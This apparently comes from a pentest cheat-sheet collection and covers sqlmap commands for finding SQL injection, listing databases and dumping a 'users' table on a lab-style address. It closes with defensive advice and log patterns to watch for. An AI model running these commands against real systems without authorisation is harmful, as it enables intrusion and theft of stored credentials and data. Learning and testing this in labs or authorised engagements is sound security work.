---
description: Find and test SQL injection
group: Web
---

## Test a URL parameter
```bash
sqlmap -u "http://10.10.10.5/item.php?id=1" --batch
```
`-u` is the address with a parameter, `--batch` accepts the default answers.

## Test a request saved from Burp
```bash
sqlmap -r request.txt -p username --batch
```
`-r` reads a whole request from a file, so POST data and cookies are included. `-p` picks the parameter.

## Test a page that needs a login
```bash
sqlmap -u "http://10.10.10.5/item.php?id=1" --cookie "PHPSESSID=abc123" --batch
```
`--cookie` sends your session cookie.

## List the databases
```bash
sqlmap -u "http://10.10.10.5/item.php?id=1" --dbs --batch
```
`--dbs` lists the databases once an injection was found.

## List tables and read one
```bash
sqlmap -u "http://10.10.10.5/item.php?id=1" -D shop --tables --batch
sqlmap -u "http://10.10.10.5/item.php?id=1" -D shop -T users --dump --batch
```
`-D` picks the database, `-T` the table, `--dump` reads its rows.

## Test more thoroughly
```bash
sqlmap -u "http://10.10.10.5/item.php?id=1" --level 3 --risk 2 --batch
```
A higher `--level` tests more places. A higher `--risk` uses payloads that can change data.

## Detect and defend
Use prepared statements (parameterised queries) and a database user with few rights. Look for `UNION SELECT` or `SLEEP(` in the web server logs.
